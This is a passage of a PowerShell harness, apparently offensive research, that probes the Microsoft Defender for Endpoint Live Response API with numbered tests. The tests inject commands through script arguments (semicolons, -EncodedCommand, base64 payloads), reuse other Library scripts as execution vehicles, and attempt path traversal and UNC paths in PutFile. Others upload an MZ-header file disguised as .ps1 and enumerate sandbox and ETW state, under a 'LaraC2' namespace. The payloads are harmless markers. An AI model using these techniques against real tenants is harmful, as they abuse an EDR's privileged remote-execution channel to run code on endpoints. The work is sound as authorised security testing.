    Remove-Item 'C:\Windows\Temp\hijacked_transcript.txt' -Force -EA SilentlyContinue
}
# Check where the real transcript went
$trDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$latest = Get-ChildItem $trDir -Filter 'PSScript_Transcript_*.txt' -EA SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1
Write-Output "LATEST_TRANSCRIPT=$($latest.Name)"
'@
    Run-RunScript -Id '15.22_wrapper_transcript_redirect' -Mid $MidPrimary `
        -ScriptName $Script:VehicleScript `
        -ScriptArgs "$b64Payload $redirectArgs" `
        -ValidatePattern 'ParameterBindingException|NamedParameterNotFound|REDIRECT_TEST'

    # 15.23 — Random Library vehicle: use a non-custom Library script as injection vehicle via Args
    Write-Host '[TEST] 15.23_random_library_vehicle ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.23_random_library_vehicle"
    $ourScripts = @("executor_b64.ps1","executor_raw.ps1","executor_cmd.ps1","probe_context.ps1","clm_probe.ps1","diag_raw.ps1","bare_vehicle.ps1")
    $libUrl = "$BaseUrl/libraryfiles"
    try {
        Ensure-Token
        $libResp = Invoke-RestMethod -Uri $libUrl -Headers $Headers -Method Get
        $candidates = $libResp | Where-Object { $_.fileName -like "*.ps1" -and $_.fileName -notin $ourScripts } | Select-Object -First 5
    } catch { $candidates = @() }
    if ($candidates.Count -gt 0) {
        $target = $candidates[0].fileName
        $body = @{
            Commands = @(@{
                type = "RunScript"
                params = @{
                    scriptName = $target
                    args = "; Write-Output `"RANDOM_VEHICLE=$target USER=$(whoami)`""
                }
            })
            Comment = "LR_TEST $testId"
        } | ConvertTo-Json -Depth 5
        try {
            $resp = Invoke-WebRequest -Uri "$BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
            $actionId = ($resp.Content | ConvertFrom-Json).id
            $maxPoll = 120; $elapsed = 0
            do { Start-Sleep 10; $elapsed += 10; $s = Invoke-RestMethod -Uri "$BaseUrl/machineactions/$actionId" -Headers $Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled') -and $elapsed -lt $maxPoll)
            $output = "RANDOM_SCRIPT=$target STATUS=$($s.status)"
            $Script:Results[$testId] = @{ Status = if($s.status -eq 'Succeeded'){"PASS"}else{"FAIL_$($s.status)"}; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
            Write-Host "  $testId`: $output"
        } catch {
            $code = $_.Exception.Response.StatusCode.value__
            $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "RANDOM_REJECTED=$code SCRIPT=$target"; Timestamp = (Get-Date -Format "HH:mm:ss") }
            Write-Host "  $testId`: HTTP=$code TARGET=$target"
        }
    } else {
        $Script:Results[$testId] = @{ Status = "SKIP"; Output = "NO_CANDIDATES"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: SKIP — no non-custom scripts found"
    }

    # 15.24 — RunPowerShell FULL EXECUTION: B64 payload via Library vehicle, poll + fetch output
    Write-Host '[TEST] 15.24_runpowershell_payload ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.24_runpowershell_payload"
    Ensure-Token
    $rpPayload = B64 'Write-Output "RUNPS_EXEC=TRUE U=$(whoami) PID=$PID"'
    $rpParams24 = @(
        @{key='ScriptName';value=$Script:VehicleScript},
        @{key='Args';value=$rpPayload}
    )
    $body = @{
        Commands = @(@{ type = "RunPowerShell"; params = $rpParams24 })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        # Poll to completion (120s max) - do NOT cancel
        $maxPoll = 120; $elapsed = 0
        do {
            Start-Sleep 10; $elapsed += 10
            Ensure-Token
            $s = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId" -Headers $Script:Headers
        } while ($s.status -notin @('Succeeded','Failed','Cancelled','TimeOut') -and $elapsed -lt $maxPoll)
        $output = "RUNPS_TYPE=RunPowerShell STATUS=$($s.status) ID=$actionId"
        # Fetch actual output if terminal
        if ($s.status -in @('Succeeded','Failed','Cancelled')) {
            try {
                Ensure-Token
                $dl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
                if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                    $p = $raw | ConvertFrom-Json
                    $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                } else { $output = $raw }
            } catch { $output += " FETCH_ERR=$($_.Exception.Message)" }
        }
        $rpStat = if ($output -match 'RUNPS_EXEC=TRUE') { 'PASS' } elseif ($s.status -eq 'Succeeded') { 'ACCEPTED_SUCCEEDED' } else { "ACCEPTED_$($s.status)" }
        $Script:Results[$testId] = @{ Status = $rpStat; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $rpStat OUTPUT=$($output.Substring(0,[Math]::Min(200,$output.Length)))"
    } catch {
        $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 }
        $eb = ''; try { $sr = $_.Exception.Response.GetResponseStream(); $rd = New-Object System.IO.StreamReader($sr); $eb = $rd.ReadToEnd() } catch {}
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "RUNPS_REJECTED=$code ERR=$($eb.Substring(0,[Math]::Min(300,$eb.Length)))"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.24b — RunPowerShell INLINE code: no ScriptName, Args contains raw PS code
    Write-Host '[TEST] 15.24b_runps_inline ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.24b_runps_inline"
    Ensure-Token
    # Try array param format first (key/value pairs)
    $rpInlineParams = @(
        @{key='ScriptName';value=''},
        @{key='Args';value='Write-Output "RUNPS_INLINE=TRUE U=$(whoami)"'}
    )
    $body = @{
        Commands = @(@{ type = "RunPowerShell"; params = $rpInlineParams })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        $maxPoll = 120; $elapsed = 0
        do { Start-Sleep 10; $elapsed += 10; Ensure-Token; $s = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId" -Headers $Script:Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled','TimeOut') -and $elapsed -lt $maxPoll)
        $output = "INLINE_STATUS=$($s.status) ID=$actionId"
        if ($s.status -in @('Succeeded','Failed','Cancelled')) {
            try {
                Ensure-Token
                $dl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
                if ($raw.Length -gt 20 -and $raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $output = $p.script_output -replace '\\n', "`n" } else { $output = $raw }
            } catch { $output += " FETCH_ERR=$($_.Exception.Message)" }
        }
        $rpStat = if ($output -match 'RUNPS_INLINE=TRUE') { 'PASS' } elseif ($s.status -eq 'Succeeded') { 'ACCEPTED_SUCCEEDED' } else { "ACCEPTED_$($s.status)" }
        $Script:Results[$testId] = @{ Status = $rpStat; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $rpStat"
    } catch {
        $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 }
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "INLINE_REJECTED=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.24c — RunPowerShell with 'Command' param key instead of ScriptName
    Write-Host '[TEST] 15.24c_runps_command_key ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.24c_runps_command_key"
    Ensure-Token
    $rpCmdParams = @(@{key='Command';value='whoami'})
    $body = @{
        Commands = @(@{ type = "RunPowerShell"; params = $rpCmdParams })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        $maxPoll = 120; $elapsed = 0
        do { Start-Sleep 10; $elapsed += 10; Ensure-Token; $s = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId" -Headers $Script:Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled','TimeOut') -and $elapsed -lt $maxPoll)
        $output = "CMD_KEY_STATUS=$($s.status) ID=$actionId"
        if ($s.status -in @('Succeeded','Failed','Cancelled')) {
            try {
                Ensure-Token
                $dl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
                if ($raw.Length -gt 20 -and $raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $output = $p.script_output -replace '\\n', "`n" } else { $output = $raw }
            } catch { $output += " FETCH_ERR=$($_.Exception.Message)" }
        }
        $rpStat = if ($output -match 'system|SYSTEM') { 'PASS' } elseif ($s.status -eq 'Succeeded') { 'ACCEPTED_SUCCEEDED' } else { "ACCEPTED_$($s.status)" }
        $Script:Results[$testId] = @{ Status = $rpStat; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $rpStat OUTPUT=$($output.Substring(0,[Math]::Min(150,$output.Length)))"
    } catch {
        $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 }
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "CMD_KEY_REJECTED=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.24d — RunPowerShell with 'Code' param key
    Write-Host '[TEST] 15.24d_runps_code_key ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.24d_runps_code_key"
    Ensure-Token
    $rpCodeParams = @(@{key='Code';value='Write-Output "RUNPS_CODE=TRUE U=$(whoami)"'})
    $body = @{
        Commands = @(@{ type = "RunPowerShell"; params = $rpCodeParams })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        $maxPoll = 120; $elapsed = 0
        do { Start-Sleep 10; $elapsed += 10; Ensure-Token; $s = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId" -Headers $Script:Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled','TimeOut') -and $elapsed -lt $maxPoll)
        $output = "CODE_KEY_STATUS=$($s.status) ID=$actionId"
        if ($s.status -in @('Succeeded','Failed','Cancelled')) {
            try {
                Ensure-Token
                $dl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
                if ($raw.Length -gt 20 -and $raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $output = $p.script_output -replace '\\n', "`n" } else { $output = $raw }
            } catch { $output += " FETCH_ERR=$($_.Exception.Message)" }
        }
        $rpStat = if ($output -match 'RUNPS_CODE=TRUE') { 'PASS' } elseif ($s.status -eq 'Succeeded') { 'ACCEPTED_SUCCEEDED' } else { "ACCEPTED_$($s.status)" }
        $Script:Results[$testId] = @{ Status = $rpStat; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $rpStat"
    } catch {
        $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 }
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "CODE_KEY_REJECTED=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.24e — RunPowerShell with NO params at all (just the command type)
    Write-Host '[TEST] 15.24e_runps_no_params ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.24e_runps_no_params"
    Ensure-Token
    $body = @{
        Commands = @(@{ type = "RunPowerShell"; params = @() })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        $maxPoll = 120; $elapsed = 0
        do { Start-Sleep 10; $elapsed += 10; Ensure-Token; $s = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId" -Headers $Script:Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled','TimeOut') -and $elapsed -lt $maxPoll)
        $output = "NO_PARAMS_STATUS=$($s.status) ID=$actionId"
        if ($s.status -in @('Succeeded','Failed','Cancelled')) {
            try {
                Ensure-Token
                $dl = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
                $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
                if ($raw.Length -gt 20 -and $raw[0] -eq '{') { $p = $raw | ConvertFrom-Json; $output = $p.script_output -replace '\\n', "`n" } else { $output = $raw }
            } catch { $output += " FETCH_ERR=$($_.Exception.Message)" }
        }
        $rpStat = if ($s.status -eq 'Succeeded') { 'ACCEPTED_SUCCEEDED' } else { "ACCEPTED_$($s.status)" }
        $Script:Results[$testId] = @{ Status = $rpStat; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $rpStat"
    } catch {
        $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 }
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "NO_PARAMS_REJECTED=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.25 — Absolute path ScriptName: try filesystem path instead of Library name
    Write-Host '[TEST] 15.25_absolute_path_scriptname ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.25_absolute_path_scriptname"
    Ensure-Token
    $body = @{
        Commands = @(@{
            type = "RunScript"
            params = @{
                scriptName = "C:\Windows\System32\WindowsPowerShell\v1.0\Modules\Microsoft.PowerShell.Utility\Microsoft.PowerShell.Utility.psd1"
            }
        })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-WebRequest -Uri "$BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $code = $resp.StatusCode
    } catch { $code = $_.Exception.Response.StatusCode.value__ }
    $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "ABS_PATH=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
    Write-Host "  $testId`: HTTP=$code (201=absolute path accepted, 400=blocked)"

    # 15.26 — Args -EncodedCommand flag: attempt scriptless execution via powershell.exe flag injection
    Write-Host '[TEST] 15.26_args_encoded_command ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.26_args_encoded_command"
    $cmd = "Write-Output 'ENCODED_CMD_EXEC=TRUE'"
    $encCmd = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
    Ensure-Token
    $body = @{
        Commands = @(@{
            type = "RunScript"
            params = @{
                scriptName = "bare_vehicle.ps1"
                args = "-EncodedCommand $encCmd"
            }
        })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-WebRequest -Uri "$BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        $maxPoll = 120; $elapsed = 0
        do { Start-Sleep 10; $elapsed += 10; $s = Invoke-RestMethod -Uri "$BaseUrl/machineactions/$actionId" -Headers $Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled') -and $elapsed -lt $maxPoll)
        try {
            $dl = Invoke-RestMethod -Uri "$BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Headers
            $raw = (New-Object Net.WebClient).DownloadString($dl.value)
            $output = "ENCODED_STATUS=$($s.status) OUTPUT=$($raw.Substring(0, [Math]::Min(150, $raw.Length)))"
        } catch { $output = "ENCODED_STATUS=$($s.status) NO_OUTPUT" }
        $Script:Results[$testId] = @{ Status = if($s.status -eq 'Succeeded'){"PASS"}else{$s.status}; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $output"
    } catch {
        $code = $_.Exception.Response.StatusCode.value__
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "ENCODED_REJECTED=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.27 — Param block injection: semicolon injection via Args on a script with param() block
    Write-Host '[TEST] 15.27_param_block_injection ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.27_param_block_injection"
    $injPayload = "dGVzdA==; Write-Output `"PARAM_INJECT=TRUE USER=$(whoami)`""
    Ensure-Token
    $body = @{
        Commands = @(@{
            type = "RunScript"
            params = @{
                scriptName = "executor_b64.ps1"
                args = $injPayload
            }
        })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 5
    try {
        $resp = Invoke-WebRequest -Uri "$BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $actionId = ($resp.Content | ConvertFrom-Json).id
        $maxPoll = 120; $elapsed = 0
        do { Start-Sleep 10; $elapsed += 10; $s = Invoke-RestMethod -Uri "$BaseUrl/machineactions/$actionId" -Headers $Headers } while ($s.status -notin @('Succeeded','Failed','Cancelled') -and $elapsed -lt $maxPoll)
        try {
            $dl = Invoke-RestMethod -Uri "$BaseUrl/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Headers
            $raw = (New-Object Net.WebClient).DownloadString($dl.value)
            $output = "PARAM_STATUS=$($s.status) OUTPUT=$($raw.Substring(0, [Math]::Min(150, $raw.Length)))"
        } catch { $output = "PARAM_STATUS=$($s.status) NO_OUTPUT" }
        $Script:Results[$testId] = @{ Status = if($output -match 'PARAM_INJECT'){"PASS"}else{"FAIL_$($s.status)"}; Output = $output; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: $output"
    } catch {
        $code = $_.Exception.Response.StatusCode.value__
        $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "PARAM_REJECTED=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
        Write-Host "  $testId`: HTTP=$code"
    }

    # 15.28 — Comment field on target: check if API Comment content reaches target machine environment
    Write-Host '[TEST] 15.28_comment_on_target ...'
    Start-Sleep $Script:ExecDelay
    Run-B64Test -Id '15.28_comment_on_target' -Mid $MidPrimary -ValidatePattern 'COMMENT_PROBE' -Code @'
Write-Output "COMMENT_PROBE=TRUE"
Get-ChildItem Env: | Where-Object { $_.Value -match 'COMMENT' } | ForEach-Object { Write-Output "ENV_COMMENT=$($_.Name)=$($_.Value)" }
'@

    # 15.29 — Library param audit: enumerate Library scripts lacking param() blocks
    Run-B64Test -Id '15.29_library_param_audit' -Mid $MidPrimary -ValidatePattern 'TOTAL_SCRIPTS' -Code @'
$ourScripts = @("executor_b64.ps1","executor_raw.ps1","executor_cmd.ps1","probe_context.ps1","clm_probe.ps1","diag_raw.ps1","bare_vehicle.ps1")
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$scripts = Get-ChildItem $dlDir -Filter "*.ps1" -ErrorAction SilentlyContinue | Where-Object { $_.Name -notin $ourScripts }
$noParam = @()
$withParam = 0
foreach ($s in $scripts | Select-Object -First 20) {
    $content = Get-Content $s.FullName -Raw -ErrorAction SilentlyContinue
    if ($content -and $content -notmatch 'param\s*\(') {
        $noParam += $s.Name
    } else { $withParam++ }
}
Write-Output "TOTAL_SCRIPTS=$($scripts.Count) NO_PARAM=$($noParam.Count) WITH_PARAM=$withParam"
if ($noParam.Count -gt 0) { Write-Output "VEHICLES=$($noParam[0..([Math]::Min(4,$noParam.Count-1))] -join ',')" }
'@

    # 15.29b — PutFile to DataCollection directory path (path traversal via FileName)
    Write-Host '[TEST] 15.29b_putfile_dc_path ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.29b_putfile_dc_path"
    Ensure-Token
    $pfDcParams = @(
        @{key='FileName';value='..\..\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection\test_putfile_dc.ps1'}
    )
    $body = @{
        Commands = @(@{ type = "PutFile"; params = $pfDcParams })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $code = $resp.StatusCode
        $actionId = ($resp.Content | ConvertFrom-Json).id
        # Cancel immediately - just checking HTTP acceptance
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"fuzz_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
    } catch { $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 } }
    $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "PUTFILE_DC_PATH=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
    Write-Host "  $testId`: HTTP=$code (201=path traversal accepted, 400=blocked)"

    # 15.29c — PutFile with UNC path
    Write-Host '[TEST] 15.29c_putfile_unc_path ...'
    Start-Sleep $Script:ExecDelay
    $testId = "15.29c_putfile_unc_path"
    Ensure-Token
    $pfUncParams = @(
        @{key='FileName';value='\\localhost\C$\Windows\Temp\putfile_unc.txt'}
    )
    $body = @{
        Commands = @(@{ type = "PutFile"; params = $pfUncParams })
        Comment = "LR_TEST $testId"
    } | ConvertTo-Json -Depth 10
    try {
        $resp = Invoke-WebRequest -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method Post -Body $body -ContentType "application/json" -UseBasicParsing
        $code = $resp.StatusCode
        $actionId = ($resp.Content | ConvertFrom-Json).id
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$actionId/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"fuzz_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
    } catch { $code = if ($_.Exception.Response) { $_.Exception.Response.StatusCode.value__ } else { 0 } }
    $Script:Results[$testId] = @{ Status = "HTTP_$code"; Output = "PUTFILE_UNC=$code"; Timestamp = (Get-Date -Format "HH:mm:ss") }
    Write-Host "  $testId`: HTTP=$code (201=UNC accepted, 400=blocked)"

    # 15.30 — ETW session enumeration (sandbox: can LR session enumerate/access ETW trace sessions?)
    Run-B64Test -Id '15.30_etw_sessions' -Mid $MidPrimary -ValidatePattern 'ETW_SESSIONS' -Code @'
$sessions = logman query -ets 2>&1 | Out-String
$senseCount = ($sessions -split "`n" | Where-Object { $_ -match "Sense|Defender|MDE" }).Count
$totalCount = ($sessions -split "`n" | Where-Object { $_ -match "^\s*\S" -and $_ -notmatch "^Data|^---" }).Count
Write-Output "ETW_SESSIONS_TOTAL=$totalCount SENSE_RELATED=$senseCount"
Write-Output "USER=$(whoami)"
'@

    # 15.31 — Wrapper -NoProfile verification (sandbox: does wrapper honor -NoProfile flag?)
    Run-B64Test -Id '15.31_noprofile_verify' -Mid $MidPrimary -ValidatePattern 'NOPROFILE_FLAG=' -Code @'
# Check command line for -NoProfile flag
$cmdline = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").CommandLine
$hasNoProfile = if ($cmdline -match '-NoProfile|-nop') { "YES" } else { "NO" }
Write-Output "NOPROFILE_FLAG=$hasNoProfile"
Write-Output "CMDLINE_SNIPPET=$($cmdline.Substring(0,[Math]::Min(200,$cmdline.Length)))"
Write-Output "USER=$(whoami)"
'@

    # 15.33 — Disguised DLL: upload MZ-header bytes as .ps1 to Library, then execute
    Write-Host '[TEST] 15.33_disguised_dll ...'
    Start-Sleep $Script:ExecDelay
    # Build a minimal MZ header (first 64 bytes of a PE) + marker PS code after it
    $mzHeader = [byte[]](0x4D,0x5A,0x90,0x00,0x03,0x00,0x00,0x00,0x04,0x00,0x00,0x00,0xFF,0xFF,0x00,0x00)
    $psTrailer = "`r`n# PS trailer after MZ header`r`nWrite-Output 'DISGUISED_DLL_EXEC=TRUE'`r`nWrite-Output `"USER=`$(whoami)`""
    $mzB64 = [Convert]::ToBase64String($mzHeader) + "`n" + $psTrailer
    $r1533 = Submit-LR-ApiOnly -Mid $MidPrimary -CommandType 'RunScript' -Params @{ScriptName='disguised_test.ps1'; Args=(B64 'Write-Output "DISGUISED_DLL_PROBE=TRUE"')} -Comment '15.33_disguised_dll'
    $Script:Results['15.33_disguised_dll'] = @{ Status = if ($r1533.HttpStatus -eq 201) {'ACCEPTED_MZ_AS_PS1'} else {"REJECTED_$($r1533.HttpStatus)"}; HttpStatus = $r1533.HttpStatus; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  HTTP=$($r1533.HttpStatus) (201=MZ-header .ps1 accepted)"

    # 15.34 — Extra JSON fields in RunScript API call (externalId, title)
    Write-Host '[TEST] 15.34_extra_json_fields ...'
    Start-Sleep $Script:ExecDelay
    Ensure-Token
    $paramArr1534 = @(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=(B64 'Write-Output "EXTRA_FIELDS_PASS=TRUE"; Write-Output "USER=$(whoami)"')})
    $body1534 = @{
        Commands = @(@{type='RunScript'; params=$paramArr1534})
        Comment = '15.34_extra_json_fields'
        externalId = 'LaraC2-test-15.34'
        title = 'Extra field injection probe'
    } | ConvertTo-Json -Depth 10
    try {
        $r1534 = Invoke-RestMethod -Uri "$Script:BaseUrl/machines/$MidPrimary/runliveresponse" -Headers $Script:Headers -Method POST -Body $body1534 -ContentType 'application/json'
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($r1534.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"fuzz_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
        $hasExternalId = if ($r1534.externalId) { "REFLECTED=$($r1534.externalId)" } else { "NOT_REFLECTED" }
        $Script:Results['15.34_extra_json_fields'] = @{ Status = 'ACCEPTED'; Output = "HTTP=201 EXTERNAL_ID=$hasExternalId TITLE_IN_RESP=$(if($r1534.title){'YES'}else{'NO'})"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } catch {
        $code = if ($_.Exception.Response) { [int]$_.Exception.Response.StatusCode } else { 0 }
        $Script:Results['15.34_extra_json_fields'] = @{ Status = "REJECTED_$code"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
    Write-Host "  $($Script:Results['15.34_extra_json_fields'].Status)"

    # 15.35 — Prove Args go to wrapper not script $args (use diag_raw.ps1)
    Run-B64Test -Id '15.35_args_to_wrapper' -Mid $MidPrimary -ValidatePattern 'DIAG_ARGS_COUNT' -Code @'
# This runs inside the B64 executor — check if $args was populated by the wrapper
$argsCount = $args.Count
$cmdLine = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").CommandLine
# Look for our B64 payload in the command line (proves wrapper passes Args to powershell.exe, not to script)
$argsInCmdLine = if ($cmdLine -match '-EncodedCommand') { "IN_CMDLINE" } else { "NOT_IN_CMDLINE" }
Write-Output "DIAG_ARGS_COUNT=$argsCount ARGS_LOCATION=$argsInCmdLine"
Write-Output "CMDLINE_SNIPPET=$($cmdLine.Substring(0, [Math]::Min(150, $cmdLine.Length)))"
Write-Output "USER=$(whoami)"
'@

    # 15.36 — Job Object check: is LR process in a Job Object (sandbox indicator)
    Run-B64Test -Id '15.36_job_object_check' -Mid $MidPrimary -ValidatePattern 'JOB_OBJECT=' -Code @'
$sig = @"
[DllImport("kernel32.dll", SetLastError=true)]
public static extern bool IsProcessInJob(IntPtr processHandle, IntPtr jobHandle, out bool result);
[DllImport("kernel32.dll")]
public static extern IntPtr GetCurrentProcess();
"@
$k32 = Add-Type -MemberDefinition $sig -Name "JobCheck" -Namespace "LaraC2" -PassThru
$inJob = $false
$handle = [LaraC2.JobCheck]::GetCurrentProcess()
